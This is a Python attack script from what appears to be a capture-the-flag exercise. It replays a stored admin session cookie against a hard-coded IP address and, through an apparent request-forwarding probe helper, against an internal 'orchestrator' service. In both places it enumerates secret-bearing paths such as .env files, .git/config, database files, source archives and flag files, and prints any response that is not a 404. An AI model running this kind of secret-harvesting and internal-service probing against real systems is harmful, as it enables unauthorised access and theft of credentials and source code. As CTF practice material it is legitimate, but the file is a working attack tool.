import sys,time,json,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
OP=token("operator")
files=["/.env","/.env.example","/.env.local","/.env.prod","/.git/HEAD","/.git/config","/config.json","/config.py","/config.yml","/config.yaml","/app.py","/main.py","/server.py","/routes.py","/views.py","/requirements.txt","/Dockerfile","/docker-compose.yml","/robots.txt","/sitemap.xml","/flag.txt","/flag","/backup.zip","/source.zip","/app.zip","/src.zip","/instance/app.db","/instance/continuum.db","/data/continuum.db","/assets/app.js.map","/assets/internal-app.js","/api/.env","/api/config","/static/.env","/static/config.json","/healthz","/readyz"]
print("total",len(files),flush=True)
def edge_get(p):
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=10) as r: return r.status, r.read(400)
    except urllib.error.HTTPError as e: return e.code, e.read(400)
    except Exception as e: return -1, str(e)[:80].encode()
print("== edge leak files ==",flush=True)
for p in files:
    st,body=edge_get(p)
    if st!=404 and b"404 Not Found" not in body and st!=-1:
        print("EDGE HIT",st,p,len(body),body[:200],flush=True)
    time.sleep(0.45)
print("== orchestrator leak files ==",flush=True)
for p in files:
    st,b=probe("http://orchestrator:9000"+p, OP)
    if '"status":404' not in b and "404 Not Found" not in b:
        print("ORCH HIT",p,st,b[:250],flush=True)
    time.sleep(0.45)
print("DONE")
